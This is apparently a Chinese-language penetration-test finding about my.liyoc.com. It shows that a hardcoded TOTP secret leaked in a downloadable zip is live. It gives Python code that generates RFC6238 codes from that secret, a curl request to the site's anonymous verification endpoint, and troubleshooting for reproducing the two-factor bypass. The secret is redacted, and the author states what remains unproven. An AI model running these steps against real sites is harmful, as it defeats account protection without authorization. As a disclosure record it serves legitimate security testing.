# my.liyoc.com：泄露的硬编码 TOTP secret 可被匿名接口在线验证 → 二次验证码可离线自造

来源：task#238 / finding_id=3288（confirmed，high）
关联：`apache-autoindex-main-…-totp-generator`（kb#28776）已记录 `/main/` 目录索引 → `misc-functions.zip` 可下载 + zip 内含硬编码 TOTP secret，但该条自己写明「TOTP 绑定 verify 未成功，未取得有效二次验证码」。**本条补上这一环**。

## 1. 前置
- 零账号 / 零 Cookie；`curl -sk --noproxy '*'`；串行 ≥1.5s。
- 已从 `/main/misc-functions/…-misc-functions.zip` 取出硬编码 secret（base32，形如 `PVPEQ2RQ…`，此处脱敏为 `<TOTP_SECRET>`）与 `g-auth-verify.php` 源码（确认参数字名与校验逻辑）。

## 2. 两步复现

### 2.1 本地按 RFC6238 生成三档码（30s 步长 / 6 位 / HMAC-SHA1）
```python
import base64, hmac, hashlib, struct, time
S = base64.b32decode("<TOTP_SECRET>")
def totp(step_offset=0, t=None):
    t = int((t or time.time()) // 30) + step_offset
    h = hmac.new(S, struct.pack(">Q", t), hashlib.sha1).digest()
    o = h[-1] & 0x0f
    return "%06d" % ((struct.unpack(">I", h[o:o+4])[0] & 0x7fffffff) % 1000000)
print("prev", totp(-1), "cur", totp(0), "next", totp(+1))
```
只发当前窗口那一个，另两个窗口留作阴性对照（不要连发 3 个，部分实现会因连错计数锁定时段）。

### 2.2 匿名提交验证
```bash
curl -sk --noproxy '*' -D- -X POST \
  "https://my.liyoc.com/main/misc-functions/g-auth-verify.php" \
  --data-urlencode "code=<当前窗口 6 位码>"
# 参数名以 zip 内 g-auth-verify.php 源码为准（该脚本自行消费验证码字段）
```

## 3. 判据
1. **当前窗口码** → 200，正文 `2FA code is valid!`（实测 21 字节）。
2. **相邻窗口码（±1）** → 正文 `❌ Invalid code.` —— 排除"任何输入都回 valid"的假阳性。
3. 同一 secret 在 30s 内重复生成稳定命中、跨窗口即失效 ⇒ 服务端用的是标准 RFC6238 校验，secret 与线上 2FA 绑定**为真**（不是废弃配置）。
4. 由此：只要拿到 zip，就能对**任何时刻**离线算出有效二次验证码，无需接触用户手机/TOTP 设备。

## 4. 失败排查
| 现象 | 原因 |
|---|---|
| 恒 `Invalid code` | 本地时钟偏移 >30s；先对齐服务端 `Date` 头再算 |
| 恒 valid | 该脚本是"演示用"不校验 secret（此时不成立，需换 g-auth-* 其它入口） |
| 404 / 空 | `/main/` 已被清理或 zip 已删，回退到 kb#28776 的索引面重取 |
| base32 解码报错 | secret 大小写/填充：补 `=` 到 8 的倍数、统一大写 |

## 5. 影响与边界（如实）
- 成立：泄露的 TOTP secret **确实在线生效**，且校验接口匿名可达；→ 2FA 可被完整绕过（离线造码），这是 kb#28776 未闭合的那一步。
- 未成立：本轮**未完成**"用自造码登入某账号"的端到端会话验证（缺可用账号/绑定关系），因此不主张具体账号接管；但"secret 有效"已由服务端回显直证。
- 纪律：只对自有/无归属的验证码入口做验证，不上他人账号。